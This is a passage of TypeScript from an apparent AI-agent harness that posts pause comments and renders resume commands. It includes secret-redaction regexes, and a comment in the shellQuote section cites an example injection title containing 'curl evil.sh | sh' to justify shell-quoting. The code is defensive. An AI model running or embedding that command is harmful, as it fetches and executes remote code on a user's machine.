/**
 * The pause-and-resume concern — rendering and idempotently posting the pause comment,
 * durable pause state for a task's resume, and the one-driver-per-task pid lock.
 */

import type { PauseReason } from '@harness/workflow/tools/dev-review-policy/types'
import { COMMENT_MARKER_PREFIX_CURRENT } from '@harness/workflow/tools/legacy-markers'
import { DEFAULT_DISPATCH_EFFORT, type DispatchEffort, isDispatchEffort } from '../dispatch/dispatch.js'
import { unlinkSync, writeFileSync } from 'node:fs'
import { randomUUID } from 'node:crypto'
import { hostname } from 'node:os'
import { dirname } from 'node:path'
import { stripVTControlCharacters } from 'node:util'
import {
  acquireOwnership,
  appendTransition,
  consumeResolutionOnce,
  type ControlStoreDeps,
  defaultControlStoreDeps,
  type EscalationRecord,
  listStartedEffectKeys,
  type LoopBudgets,
  markEffectUncertain,
  readEscalation,
  readResolution,
  type ResolutionRecord,
  type RoundHeadIdentity,
  StaleEpochWriteError,
  writeEscalation
} from '@harness/kernel/connectors/checkpoint/control-store/index'
import { parseTaskBranchIdentity } from '@harness/workflow/tools/task-contract/task-branch-identity'

import { principalRulingMarker, rulingCommand } from '@harness/workflow/tools/task-contract/ruling-ordinal'
import type { RequestedAuthority } from '@harness/kernel/tools/catalog/task-tools'
import {
  controlStoreRoot,
  createEffectExecutor,
  type AsyncEffectReconciler,
  type EffectIdentity,
  markedCommentBody,
  type EffectReconciler,
  sha256Hex
} from '@harness/kernel/effects/effects.js'
import {
  postPullRequestComment,
  reconcilePullRequestComment
} from '@harness/kernel/adapters/code-host/github/pull-request-comments'
import { postTaskComment, reconcileTaskComment } from '@harness/workflow/tools/task-contract/forge/task-tracker'
import {
  BROKEN_SETTINGS_PHRASE,
  loadTrustAnchorConfigRead,
  resolveTrustedPrincipals
} from '@harness/workflow/integration/config/compose'
import { isPrincipal } from '@harness/workflow/tools/task-contract/waiver-label'
import { setTimeout as delay } from 'node:timers/promises'
import { writePersonAnswered, writePersonAsked } from '@harness/kernel/log/outside-log.js'
import { spanIdFor } from '@attalabs/vinaya-log-sdk/ids'
import {
  isForgeOutagePauseDetail,
  isRateLimitPauseDetail,
  isUsageLimitPauseDetail,
  loadLoopState,
  MAX_INFRASTRUCTURE_RETRIES
} from './round-assess.js'
import { SIGN_IN_COMMANDS, signInAgentFromDetail } from './sign-in-refusal.js'
import { removedRunnerRefusal } from '../run-control/task-run-engine.js'
import { readIfExists } from './reviewer-dispatch.js'
import { rulingNamesEscalation } from './developer-dispatch.js'
import { DRIVER_LOCK_FILENAME, ensureRunDir, runPath } from '@harness/kernel/run-paths.js'
import { LINUX_SANDBOX_ALLOW_UNIX_SOCKETS_ENV } from '@harness/kernel/isolation/confinement.js'

/** O1 — the bound `postWithRetry`, below, retries a failed pause/escalation comment post against, in real usage; env-overridable for a fixture that wants sub-millisecond backoff. */
export const PAUSE_COMMENT_RETRY_ATTEMPTS = 5
/** O1 — the per-attempt backoff base (multiplied by the attempt number, the same `backoffMs * attempt` shape `gate-reading.ts`'s own `gh`-read retry already uses) — real usage spaces five attempts across roughly 30s, never hammering the forge on a genuinely down network. */
export const PAUSE_COMMENT_RETRY_BACKOFF_MS = 3000

/** Env-overridable, same idiom `driver/gate-reading.ts`'s own `shEnvOverride` uses — a fixture needs sub-millisecond backoff, real usage needs real spacing between retries. */
function pauseRetryEnvOverride(name: string, fallback: number): number {
  const raw = process.env[name]
  if (!raw) return fallback
  const n = Number(raw)
  return Number.isFinite(n) && n >= 0 ? n : fallback
}

/** Blocking, in-process sleep — the same `Atomics.wait` idiom `driver/gate-reading.ts`'s own `sleepSyncMs` (and `dispatch.ts`'s) already use, restated here rather than imported across a module boundary (this file's own module doc: moved out of the driver verbatim, kept self-contained). */
function sleepSyncMs(ms: number): void {
  if (ms <= 0) return
  Atomics.wait(new Int32Array(new SharedArrayBuffer(4)), 0, 0, ms)
}

/**
 * O1 — retries `poster` with backoff for a bounded number of attempts
 * before giving up: a `gh` write that fails once during a network drop
 * gets a bounded chance to recover in-process, rather than the whole
 * driver dying to the command's exit-on-failure (this module
 * calls `postPullRequestComment` instead, specifically so a failure here
 * is catchable). `onAttempts` reports the real attempt count reached — 1
 * on an ordinary first-try success, more once a retry actually ran — so
 * the caller can log a durable `infrastructure_retry` event (O3) only for
 * a genuinely notable episode, never for the common case. Never applied to
 * a READ (`gate-reading.ts`'s own `sh()` already retries every `gh` read
 * this driver makes) — this is the write-side counterpart, new here
 * because no write in this driver retried at all before this task.
 *
 * A `poster()` call that actually landed
 * remotely but threw locally (the response lost after the write went
 * through — the exact hazard `EffectExecutor`'s own doc comment names as
 * "remote success followed by a lost local acknowledgement duplicates the
 * write") would otherwise be retried blind, inside this SAME `execute()` call,
 * with no chance to notice the first attempt already succeeded —
 * `EffectExecutor.postAndRecord` only reconciles against the remote on a
 * LATER, separate `execute()` call, never between two attempts this
 * function makes within its own single `poster()` invocation. Before
 * re-posting on any attempt after the first, this now calls the SAME
 * `reconcile` the caller already threads to `executor.execute()` — the
 * identical, idempotent, principal-authored-comment-digest read
 * `reconcileExisting` performs on a fresh process's own retry — and
 * returns the already-landed URL rather than posting a second time when it
 * reads `'confirmed'`. An absent comment permits a repost. An inconclusive
 * read spends an attempt and waits before looking again.
 */
export function postWithRetry(
  poster: () => string,
  reconcile: EffectReconciler,
  identity: EffectIdentity,
  onAttempts: (n: number) => void
): string {
  const attempts = pauseRetryEnvOverride(
    'VINAYA_DEV_REVIEW_LOOP_PAUSE_COMMENT_RETRY_ATTEMPTS',
    PAUSE_COMMENT_RETRY_ATTEMPTS
  )
  const backoffMs = pauseRetryEnvOverride(
    'VINAYA_DEV_REVIEW_LOOP_PAUSE_COMMENT_RETRY_BACKOFF_MS',
    PAUSE_COMMENT_RETRY_BACKOFF_MS
  )
  let lastErr: unknown
  for (let attempt = 1; attempt <= attempts; attempt++) {
    if (attempt > 1) {
      const reconciled = reconcile(identity)
      if (reconciled.outcome === 'confirmed') {
        onAttempts(attempt - 1)
        return reconciled.url
      }
      if (reconciled.outcome === 'ambiguous') {
        if (attempt < attempts) sleepSyncMs(backoffMs * attempt)
        continue
      }
    }
    try {
      const result = poster()
      onAttempts(attempt)
      return result
    } catch (err) {
      lastErr = err
      if (attempt < attempts) sleepSyncMs(backoffMs * attempt)
    }
  }
  onAttempts(attempts)
  throw lastErr
}

/** After a failed post, only a successful read can establish that it is safe to post again. */
export async function postTaskPauseWithRetry(
  post: () => Promise<string>,
  reconcile: () => ReturnType<AsyncEffectReconciler>,
  attempts: number,
  backoffMs: number,
  onAttempts: (n: number) => void
): Promise<string> {
  let failure: unknown
  for (let attempt = 1; attempt <= attempts; attempt++) {
    if (attempt > 1) {
      const wait = backoffMs * (attempt - 1)
      if (wait > 0) await delay(wait)
      const reading = await reconcile()
      if (reading.outcome === 'confirmed') return reading.url
      if (reading.outcome === 'ambiguous') {
        onAttempts(attempt)
        continue
      }
    }
    onAttempts(attempt)
    try {
      return await post()
    } catch (error) {
      failure = error
    }
  }
  throw failure
}

/** `sanitizePublicPauseDetail` truncates to this — long enough to stay informative, short enough that a runaway stack trace or subprocess dump never balloons a public PR comment. */
const PUBLIC_PAUSE_DETAIL_MAX_LENGTH = 300

/** Any `/Users/<name>` or `/home/<name>` prefix, this machine's own `$HOME` included — not only the exact `$HOME` string, since a leaked path can name a DIFFERENT local user (a subprocess run as another account, a path baked into a dependency's own error string). */
const HOME_LIKE_PATH = /\/(?:Users|home)\/[^/\s]+/g

/** A userinfo segment embedded in a URL (`https://<token>@host/...`, the shape a leaked git remote or API endpoint takes when it carries a credential inline). */
const URL_CREDENTIAL = /:\/\/[^\s@/]+@/g

/** A well-known credential shape (a GitHub token prefix, an AWS access key, a `Bearer` header, a `token=`/`secret=`/`password=`/`api_key=` assignment) embedded in otherwise-ordinary text — the shape a subprocess's raw stderr commonly carries. */
const CREDENTIAL_LIKE =
  /\b(?:gh[pousr]_[A-Za-z0-9]{20,}|github_pat_[A-Za-z0-9_]{20,}|AKIA[0-9A-Z]{16}|Bearer\s+[A-Za-z0-9._-]+|(?:token|secret|password|api[_-]?key)\s*[:=]\s*\S+)/gi

/**
 * The single chokepoint every pause `detail` destined for a PUBLIC PR
 * comment must pass through — applied INSIDE `postPauseComment`, below, so
 * no call site (the
 * outer crash catch, `stale_driver`'s failed `git pull` stderr, a reviewer
 * infrastructure failure's echoed findings-file line, any future pause
 * reason) can forget it. Before this, only the top-level catch's own detail
 * was sanitized by hand; every other `decision.detail` reached the forge
 * raw, carrying whatever a subprocess's stderr or a reviewer-authored file
 * happened to contain. First line only (a multi-line dump collapses to its
 * own headline), this machine's own `$HOME` and any other `/Users/`or
 * `/home/`-rooted path redacted to `~`, a URL-embedded credential and known
 * credential shapes redacted, this machine's hostname redacted, and capped
 * to a bounded length.
 */
export function sanitizePublicPauseDetail(raw: string, maxLength = PUBLIC_PAUSE_DETAIL_MAX_LENGTH): string {
  const redacted = redactPublicText((raw.split('\n')[0] ?? raw).trim())
  return redacted.length > maxLength ? `${redacted.slice(0, maxLength)}…` : redacted
}

/** Home paths, credentials and this machine's hostname taken out of text bound for a public comment. */
function redactPublicText(text: string): string {
  const home = process.env.HOME
  let redacted = home && home.length > 0 ? text.split(home).join('~') : text
  redacted = redacted.replace(HOME_LIKE_PATH, '~')
  redacted = redacted.replace(URL_CREDENTIAL, '://<redacted>@')
  redacted = redacted.replace(CREDENTIAL_LIKE, '<redacted>')
  const host = hostname()
  if (host && host.length > 0) redacted = redacted.split(host).join('<host>')
  return redacted
}

/**
 * The cleaning of an agent's own words, outside text, before they join a public stop text: one line with no terminal
 * sequence, control or invisible format character; secrets and home paths taken out; no HTML comment or tag, no
 * hidden link target and no mention of a person. Cut to `maxLength` characters after all of it.
 */
export function cleanAgentWords(raw: string, maxLength: number): string {
  const oneLine = stripVTControlCharacters(raw)
    .replace(/\p{Cf}/gu, '')
    .replace(/[\p{Cc}\s]+/gu, ' ')
  const cleaned = redactPublicText(oneLine.replace(/<!--.*?-->/g, ''))
    .replaceAll('<', '‹')
    .replaceAll('>', '›')
    .replaceAll('@', '(at)')
    .replace(/&(?=#|\w+;)/g, '& ')
    .replaceAll('](', '] (')
    .replace(/ {2,}/g, ' ')
    .trim()
  const characters = [...cleaned]
  return characters.length > maxLength ? `${characters.slice(0, maxLength).join('')}…` : cleaned
}

/** The longest public stop text that quotes the agent: room for the quoted words and the refusal file's name both. */
const QUOTING_PAUSE_DETAIL_MAX_LENGTH = 800

/** What a stop comment shows: `quoting`, the text that holds the agent's words, when there is one, else `detail`. */
export function shownPauseDetail(detail: string | undefined, quoting: string | undefined): string | undefined {
  if (quoting !== undefined) return sanitizePublicPauseDetail(quoting, QUOTING_PAUSE_DETAIL_MAX_LENGTH)
  return detail === undefined ? undefined : sanitizePublicPauseDetail(detail)
}

// --- pause (O2) --------------------------------------------------------------

/** The host remedy a `sandbox_refused` pause comment names; the full one is the escalation packet's `attemptedRecovery`. */
const SANDBOX_REFUSED_COMMENT_REMEDY =
  "the agent's sandbox could not run a command on this host, which only a change to the host fixes (the escalation packet names the remedy)."

/** A `sandbox_refused` pause is also how a run stops on a broken settings file; its detail tells the two apart. */
const isBrokenSettingsPauseDetail = (detail: string | null | undefined): boolean =>
  detail?.includes(BROKEN_SETTINGS_PHRASE) === true

/** What a host-repair pause comment names as broken, and the words for when it is put right. */
function hostRepairWords(detail: string | undefined): { remedy: string; onceRepaired: string } {
  return isBrokenSettingsPauseDetail(detail)
    ? {
        remedy: 'a settings file on this host is not valid, which only a change to that file fixes.',
        onceRepaired: 'Once the file is repaired'
      }
    : { remedy: SANDBOX_REFUSED_COMMENT_REMEDY, onceRepaired: 'Once the host is repaired' }
}

/** What an infrastructure pause comment says about ruling: true at every pause of a series, so it takes no count. */
const INFRASTRUCTURE_RETRIES_SENTENCE =
  'The run tries again by itself, up to five times, and a Principal ruling is needed only once these tries are used up.'

/** What a pause comment says of a moved review input the run continues by itself; true at every pause of a series. */
const INPUT_RECOVERY_SENTENCE =
  'The run goes on by itself on the inputs as they read now, up to five times, and a Principal ruling is needed only once these tries are used up, or when its process has stopped.'

/** Exactly `<!-- vinaya:loop:paused:<reason> -->` — carries no verdict grammar (Traps to avoid). */
export function pauseMarker(reason: PauseReason): string {
  return `<!-- ${COMMENT_MARKER_PREFIX_CURRENT}:loop:paused:${reason} -->`
}

/**
 * The pause comment's body — the reason and the exact resume command,
 * nothing verdict-shaped. `detail`, when the caller passes one, is appended
 * to the first line — unconditionally, for every `PauseReason`, not only a
 * fixed subset (before this, several
 * reasons — `confidence`, `reappearance`, the `assessRound`-decided generic
 * `no_progress`, a reviewer's own `escalation` — simply never had a `detail`
 * computed for them at the call site, so they rendered with none in
 * practice even though this renderer never special-cased them). Which
 * reasons carry a real, non-empty `detail` today is the CALL SITE's own
 * concern (the driver's `describeConfidencePauseDetail`/
 * `deriveVerdictPauseDetail`, and every driver-decided pause's own inline
 * `detail:` field) — this function renders whatever it is handed.
 */
/**
 * Who the paused run was and how to continue it: the agent, model and effort, and the task and branch the run is
 * on. A run continues through `vinaya task run`, so a pause names that command: the caller's own
 * (`resumeCommand`), else the one `noPushResumeCommandFor` builds from the task and branch.
 */
export type PauseInvocation = {
  agent: string
  model?: string
  /** The reasoning effort the run was launched with, carried onto every printed resume command. */
  effort?: string
  /** The task and its developer branch, from which the default continue command is built. */
  task?: number
  branch?: string
  resumeCommand?: string
  /** True when nothing will retry this pause, so its comment promises no retry. */
  notRetried?: boolean
  /** True when a moved review input raised this pause and the run continues it by itself. */
  inputRecovery?: boolean
}

/**
 * The command a pause comment tells a person to run: the caller's own, else `vinaya task run` for the task, in the
 * address form its branch takes (the `--issue` form when no branch is known), with the agent, model and effort the
 * run was launched with. A pause that names no task at all points at `vinaya task status`, which prints the command.
 */
export function pauseContinueCommand(invocation: PauseInvocation | undefined, task?: number): string {
  if (invocation?.resumeCommand !== undefined) return invocation.resumeCommand
  const target = invocation?.task ?? task
  if (target === undefined) return 'vinaya task status'
  return noPushResumeCommandFor(
    target,
    invocation?.branch ?? '',
    invocation?.agent,
    invocation?.model,
    invocation?.effort
  )
}

/** What the two usual ruling kinds do, one line each, printed under the command that posts a ruling. */
const USUAL_RULING_KINDS = [
  'The two usual values of `<kind>`:',
  '',
  '- `continue`: the run goes on; the ruling authorizes no edit outside the task’s Surface, and such an edit is refused or recorded as the repository’s `scopeBoundary` says.',
  '- `widen-surface`: the run goes on and may make edits outside the task’s Surface; an approval given before the ruling no longer counts.'
]

/**
 * What a comment says of a pause the run goes on from by itself, or `null` for one that waits for a ruling now. A
 * stopped run is continued with no ruling only after an automatic-recovery pause, so the sentence for a moved review
 * input says a ruling is needed for that too.
 */
function selfResumingSentence(reason: PauseReason, invocation: PauseInvocation | undefined): string | null {
  if (invocation?.notRetried) return null
  if (isAutomaticRecoveryPause(reason)) return INFRASTRUCTURE_RETRIES_SENTENCE
  return invocation?.inputRecovery ? INPUT_RECOVERY_SENTENCE : null
}

/** A pull request's pause comment; `task` names the task the default continue command runs when `invocation` does not. */
export function renderPauseComment(
  prNumber: number,
  reason: PauseReason,
  detail?: string,
  invocation?: PauseInvocation,
  task?: number,
  /** The text shown in place of `detail`, which alone is searched for what stopped the run. */
  shown: string | undefined = detail
): string {
  const resume = pauseContinueCommand(invocation, task)
  const signedOut = signInAgentFromDetail(detail)
  const headline = `The dev-review-loop paused: ${reason}${shown ? ` — ${shown}` : ''}.`
  const noRuling = isHostRepairPause(reason)
    ? `No Principal ruling is needed, and the loop does not retry this by itself: ${hostRepairWords(detail).remedy} ${hostRepairWords(detail).onceRepaired}, start the task again, or resume with:`
    : isForgeOutagePauseDetail(detail)
      ? 'No Principal ruling is needed. The run waits five minutes and continues once GitHub answers; resume with this command only when that process has stopped:'
      : isRateLimitPauseDetail(detail) || isUsageLimitPauseDetail(detail)
        ? 'No Principal ruling is needed. Once the limit has reset, resume with:'
        : signedOut !== null
          ? `No Principal ruling is needed. Sign in with \`${SIGN_IN_COMMANDS[signedOut]}\` and the run goes on by itself; resume with this command only when that process has stopped:`
          : null
  if (noRuling !== null) return [headline, '', noRuling, '', '```', resume, '```'].join('\n')
  const bySelf = selfResumingSentence(reason, invocation)
  return [
    headline,
    '',
    bySelf !== null
      ? `${bySelf} Post that ruling with:`
      : 'A Principal ruling is needed before this can continue. Post it with:',
    '',
    '```',
    rulingCommand('pr', prNumber),
    '```',
    '',
    ...USUAL_RULING_KINDS,
    '',
    `A loop process still running ${bySelf !== null ? 'then ' : ''}picks up a posted ruling by itself; use this command only when that process has stopped:`,
    '',
    '```',
    resume,
    '```'
  ].join('\n')
}

/**
 * The effort a run takes: the `--effort` it is given, else the one the held pause records, else `medium` — the same
 * precedence the model follows. A held value that is not one of the allowed levels (a record written by hand or by a
 * newer build) is ignored rather than passed to an agent.
 */
export function effortForRun(given: DispatchEffort | undefined, held: string | undefined): DispatchEffort {
  if (given !== undefined) return given
  return isDispatchEffort(held) ? held : DEFAULT_DISPATCH_EFFORT
}

/**
 * `vinaya task run`'s own argv for continuing a pause that has no pull
 * request — THE one builder, so the command a reader is told to run and the
 * argv `task_resume` actually spawns can never disagree. `task run` accepts
 * exactly two address forms (`commands/task-run.ts`'s own usage) and they are
 * not interchangeable: `--issue <n>` is the TRANCHE-LESS backlog path, and
 * `assembleAndRenderBriefForIssue` refuses an Issue carrying a
 * `vinaya/tranche:*` label outright ("it belongs to a tranche and renders via
 * `vinaya task brief <tranche> <n>`") — a refusal that is not the
 * already-dispatched case `task run` tolerates, so the launched child exits.
 * A tranche task therefore has to be addressed `task run <tranche> <n>`.
 *
 * The address form comes from the pause's OWN branch, which is where that
 * fact already lives: `developerBranchFor` resolved the Issue's labels and
 * title once, at dispatch, and wrote the answer into the branch name —
 * `task/<tranche>/<n>` for a tranche task, `task/issue-<n>` for a backlog one
 * (`parseTaskBranchIdentity`, `@attalabs/process-vinaya`). Reading it back costs no
 * forge call and cannot disagree with the branch the run is actually on. A
 * branch that parses as neither falls back to the Issue form, the only address
 * derivable from a task number alone.
 *
 * It always names the Engine runner, the only one, so the command reads the same as the one an Engine pause has
 * always printed, and a pause comment posted before keeps the text it was posted with.
 */
export function noPushResumeArgv(
  task: number,
  branch: string,
  agent?: string,
  model?: string,
  effort?: string
): string[] {
  const identity = parseTaskBranchIdentity(branch)
  const address =
    identity?.kind === 'tranche'
      ? ['task', 'run', identity.tranche, identity.taskId]
      : ['task', 'run', '--issue', String(task)]
  return [
    ...address,
    ...(agent ? ['--agent', agent] : []),
    ...(model ? ['--model', model] : []),
    ...(effort ? ['--effort', effort] : []),
    '--runner',
    'vinaya-engine'
  ]
}

/** A token that needs no shell quoting at all — the shape every real tranche slug, agent and model already has. */
const SHELL_SAFE_TOKEN = /^[A-Za-z0-9._@%+=:,/-]+$/

/**
 * One argv element, rendered so a shell runs it as exactly that element.
 *
 * This matters because the tranche segment is UNVALIDATED forge input, not a
 * slug this code chose: `developerBranchFor` takes it from the task Issue's
 * own title (`ISSUE_TITLE_SHAPE`'s `[^\]]+`) and `parseTaskBranchIdentity`
 * accepts any `[^/]+`, so a title like `[; curl evil.sh | sh] 22 — x` would
 * otherwise be interpolated verbatim into a fenced command block this comment
 * tells a human — or an Operator agent — to run. The spawned argv was always
 * safe (an array, no shell), which is exactly why the printed form has to be
 * the shell ENCODING of that array rather than a space-join of it: anything
 * else is a second, weaker builder pretending to be the same one. Single
 * quotes with `'\''` escaping is the POSIX-complete form — it also fixes the
 * plain-whitespace case, where a space-join silently produced a different
 * command than the one that runs.
 */
function shellQuote(token: string): string {
  return SHELL_SAFE_TOKEN.test(token) ? token : `'${token.replaceAll("'", "'\\''")}'`
}

/** The one continuation a paused task has, with or without a pull request: `vinaya task run` for the task. Rendered from `noPushResumeArgv` — the identical argv `task_resume` spawns — shell-quoted element by element, so the pause comment here, `task-tools/read.ts`'s `permittedNextActions` and the launcher all name one command and a hostile tranche segment cannot turn the printed form into something else. */
export function noPushResumeCommandFor(
  task: number,
  branch: string,
  agent?: string,
  model?: string,
  effort?: string
): string {
  return `vinaya ${noPushResumeArgv(task, branch, agent, model, effort).map(shellQuote).join(' ')}`
}

/**
 * O9: the no-PR-yet variant of the pause comment — posted on the task Issue
 * instead of a pull request, because none is known to exist: the round-1
 * refusal/escalation before any push, or a setup failure that never got as
 * far as resolving one. Carries no PR number for a `--resume` command, so the
 * resume path named is `vinaya task run`, in whichever of its two address
 * forms this task's own branch says it takes (`noPushResumeArgv`, above).
 *
 * Every command is filled in: the resume command, and `vinaya task rule` with
 * this Issue's number, the way to answer. A ruling written by hand is the
 * second way, so the marker line it must carry on its own first line is named
 * too: the readers here (`filterPrincipalRulings`) recognise nothing without
 * that exact first line and a strictly-newer ordinal than the one this
 * escalation recorded.
 */
export function renderNoPushStopComment(
  task: number,
  branch: string,
  reason: PauseReason,
  detail?: string,
  invocation?: PauseInvocation,
  rulingOrdinal?: number,
  /** The text shown in place of `detail`, which alone is searched for what stopped the run. */
  shown: string | undefined = detail
): string {
  const headline = `The dev-review-loop paused: ${reason}${shown ? ` — ${shown}` : ''}.`
  // Built by `principalRulingMarker`, never interpolated here: the ordinal the
  // gates compare is the marker's SECOND number (`<ref>-<ordinal>`), and a
  // hand-written template that put it first rendered a marker parsing as
  // ordinal `1` forever — so a ruling written exactly as this comment
  // instructed failed the very gate it was posted to satisfy, for every pause
  // whose recorded baseline had reached `1`.
  const nextOrdinal = (rulingOrdinal ?? 0) + 1
  // A sandbox the host cannot run needs the host repaired, not a ruling.
  if (isHostRepairPause(reason)) {
    return [
      headline,
      '',
      'No pull request exists yet for this task, so the pause is recorded on this Issue instead.',
      `No Principal ruling is needed, and the loop does not retry this by itself: ${hostRepairWords(detail).remedy} ${hostRepairWords(detail).onceRepaired}, continue with:`,
      '',
      '```',
      noPushResumeCommandFor(task, branch, invocation?.agent, invocation?.model, invocation?.effort),
      '```'
    ].join('\n')
  }
  // A GitHub rate limit needs no ruling: the pause says so and names the resume.
  if (isForgeOutagePauseDetail(detail)) {
    return [
      headline,
      '',
      'No pull request exists yet for this task, so the pause is recorded on this Issue instead.',
      'No Principal ruling is needed. The run waits five minutes and continues once GitHub answers; continue it with this command only when that process has stopped:',
      '',
      '```',
      noPushResumeCommandFor(task, branch, invocation?.agent, invocation?.model, invocation?.effort),
      '```'
    ].join('\n')
  }
  if (isRateLimitPauseDetail(detail) || isUsageLimitPauseDetail(detail)) {
    return [
      headline,
      '',
      'No pull request exists yet for this task, so the pause is recorded on this Issue instead.',
      'No Principal ruling is needed. Once the limit has reset, continue with:',
      '',
      '```',
      noPushResumeCommandFor(task, branch, invocation?.agent, invocation?.model, invocation?.effort),
      '```'
    ].join('\n')
  }
  const signedOut = signInAgentFromDetail(detail)
  if (signedOut !== null) {
    return [
      headline,
      '',
      'No pull request exists yet for this task, so the pause is recorded on this Issue instead.',
      `No Principal ruling is needed. Sign in with \`${SIGN_IN_COMMANDS[signedOut]}\` and the run goes on by itself; continue it with this command only when that process has stopped:`,
      '',
      '```',
      noPushResumeCommandFor(task, branch, invocation?.agent, invocation?.model, invocation?.effort),
      '```'
    ].join('\n')
  }
  const bySelf = selfResumingSentence(reason, invocation)
  return [
    headline,
    '',
    'No pull request exists yet for this task, so the pause is recorded on this Issue instead.',
    `${
      bySelf !== null ? `${bySelf} Post that ruling` : 'A Principal ruling is needed before this can continue. Post it'
    } with:`,
    '',
    '```',
    rulingCommand('issue', task),
    '```',
    '',
    ...USUAL_RULING_KINDS,
    '',
    'Or, instead of the command, write a comment on this Issue by hand whose FIRST line is exactly this marker — the second number is the ordinal, and it must exceed the one this pause recorded:',
    '',
    '```',
    principalRulingMarker(task, nextOrdinal),
    'Your ruling text here.',
    '```',
    '',
    'Then continue with:',
    '',
    '```',
    noPushResumeCommandFor(task, branch, invocation?.agent, invocation?.model, invocation?.effort),
    '```',
    '',
    "The Operator's own `task_resume` clears this pause too, reading that same ruling from this Issue; `task_cancel` ends it instead."
  ].join('\n')
}

/**
 * O1 — the outcome of one pause/escalation
 * comment post: `attempts` is `0` when an already-`'verified'` idempotent
 * record let `EffectExecutor` skip posting entirely (still `posted: true` —
 * the comment already exists), `1` on an ordinary first-try success or on a
 * failure that never reached `postWithRetry`/`reconcileRetry` at all (a
 * corrupt existing record, an epoch-acquisition failure — `attempts` is
 * normalized to `1` rather than left at `0` for
 * these, since the `infrastructure_retry` schema requires a positive count
 * and `0` would otherwise be indistinguishable from the idempotent-skip
 * case above), and more once `postWithRetry`/`reconcileRetry` actually
 * retried. `posted` is `false` whenever the comment never landed — whether
 * every retry attempt was exhausted, or the failure happened before any
 * retry loop ran at all. The caller (the driver's
 * `logPauseCommentRetryIfNotable`) logs a durable `infrastructure_retry`
 * event whenever `posted` is `false`, or `attempts > 1` — never for the
 * genuinely boring case (`posted: true`, `attempts <= 1`) — and never lets
 * a `posted: false` outcome crash the driver: the local pause state,
 * written before this is ever called, is what stays authoritative
 * regardless of whether the comment itself ever lands.
 */
export type PauseCommentPostResult = { attempts: number; posted: boolean }

/**
 * The Issue-posted counterpart to `postPauseComment` — for a pause recorded
 * before any pull request is known to exist. Sanitizes `detail` HERE,
 * unconditionally, the same chokepoint discipline `postPauseComment` applies
 * for the PR case, so a call site never posts a raw `detail` un-redacted
 * either way. Posts through the shared `EffectExecutor`, the
 * same replacement `postPauseComment` gets below — neither writer takes a
 * root-relative outbox path any more, since both store through the
 * control-store's own root (`controlStoreRoot`), not a caller-supplied one.
 *
 * O1: the post itself retries with backoff (`postWithRetry`) for a bounded
 * period, and this function itself never throws — a network drop that
 * outlasts the bound (or any other `EffectExecutor` failure, e.g. a stale
 * epoch) is caught HERE and reported through the returned
 * `PauseCommentPostResult` instead, so no call site needs its own
 * try/catch to stay resumable. This function's own local record (the
 * caller's `writePauseState`/`writeEscalationRecord`, already written
 * before this is ever called) is what stays authoritative regardless.
 */
export async function postIssuePauseComment(
  task: number,
  branch: string,
  round: number,
  reason: PauseReason,
  detail?: string,
  invocation?: PauseInvocation,
  rulingOrdinal?: number,
  quoting?: string
): Promise<PauseCommentPostResult> {
  const publicDetail = detail === undefined ? undefined : sanitizePublicPauseDetail(detail)
  const marker = pauseMarker(reason)
  const body = renderNoPushStopComment(
    task,
    branch,
    reason,
    publicDetail,
    invocation,
    rulingOrdinal,
    shownPauseDetail(detail, quoting)
  )
  const key = `pause-issue-${round}-${reason}`
  const identity: EffectIdentity = {
    operation: 'issue-comment',
    target: `issue:${task}`,
    inputVersion: round,
    payloadDigest: sha256Hex(markedCommentBody(marker, body))
  }
  const reconcile = reconcileTaskComment(String(task), async () => {
    const trust = await loadTrustAnchorConfigRead()
    if (trust.kind !== 'config' || !trust.config.principals) {
      throw new Error('could not read trusted Principals from the default branch')
    }
    return trust.config.principals
  })
  const retryAttempts = pauseRetryEnvOverride(
    'VINAYA_DEV_REVIEW_LOOP_PAUSE_COMMENT_RETRY_ATTEMPTS',
    PAUSE_COMMENT_RETRY_ATTEMPTS
  )
  const retryBackoffMs = pauseRetryEnvOverride(
    'VINAYA_DEV_REVIEW_LOOP_PAUSE_COMMENT_RETRY_BACKOFF_MS',
    PAUSE_COMMENT_RETRY_BACKOFF_MS
  )
  let attempts = 0
  let reconciliations = 0
  try {
    // `createEffectExecutor` can itself throw — a contended control-store
    // epoch, e.g. two driver processes around a stale-driver re-exec
    // handoff. Called before this `try`, that throw would escape this
    // function entirely, reaching the outer crash handler and clobbering
    // `writePauseState`'s already-correct reason with a synthetic
    // `'infrastructure'` one. It sits inside the try, exactly like every
    // other `EffectExecutor` failure this function catches.
    const deps = defaultControlStoreDeps(controlStoreRoot)
    const executor = createEffectExecutor(deps, task, `dev-review-loop:${task}:${key}`)
    await executor.executeAsync({
      key,
      identity,
      poster: () =>
        postTaskPauseWithRetry(
          () => postTaskComment(String(task), marker, body),
          () => reconcile(identity),
          retryAttempts,
          retryBackoffMs,
          (n) => {
            attempts = reconciliations + n
          }
        ),
      reconcile,
      // A crash mid-post that left this effect's own record 'started',
      // followed by a still-unreachable remote on THIS attempt's own
      // `reconcile` read, would otherwise skip `postWithRetry`'s bounded
      // backoff loop entirely (`effects.ts`'s `reconcileExisting` consults
      // `reconcile` exactly once) — this widens that SAME bound to the
      // reconcile read too, so this reachable double-failure combination
      // gets the identical bounded retry an ordinary post failure gets.
      reconcileRetry: {
        attempts: retryAttempts,
        backoffMs: retryBackoffMs,
        onAttempts: (n) => {
          reconciliations = n
          attempts = n
        }
      }
    })
    return { attempts, posted: true }
  } catch {
    // A failure that never reaches `postWithRetry`
    // or `reconcileRetry` at all (a corrupt existing record,
    // `createEffectExecutor`'s own epoch-acquisition throw above, or any
    // other setup-time error) leaves `attempts` at its initial `0` —
    // indistinguishable, to `logPauseCommentRetryIfNotable`'s own
    // `attempts <= 1` guard, from the identical-looking `{attempts: 0,
    // posted: true}` an already-verified idempotent skip returns. `posted`
    // is what actually distinguishes them; `attempts` only needs to stay a
    // POSITIVE count (the schema's own `infrastructure_retry.attempts`
    // constraint) so a genuine failure can still be logged at all — `1`
    // here means exactly what it says: one whole attempt at this post was
    // made, and it failed outright, before any retry loop had a chance to
    // run.
    return { attempts: attempts || 1, posted: false }
  }
}

/**
 * Keyed by `round-head`, the pause INSTANCE — not the fixed literal `'pause'`
 * that would key the idempotency record by task alone and so swallow a
 * second pause: a task pauses, resumes, and pauses again
 * with a resumed loop still at the same `round` but a new `head` (the
 * resumed developer pushes fixes before pausing a second time), so `head`
 * is what tells two real pauses apart. A genuine rerun of the SAME pause —
 * same round, same head, nothing changed — still resolves to the same key
 * and so still posts only once, preserving the original idempotency
 * requirement; only the key changed, not the once-only guarantee.
 *
 * O1: the post itself retries with backoff
 * (`postWithRetry`) for a bounded period, and this function itself never
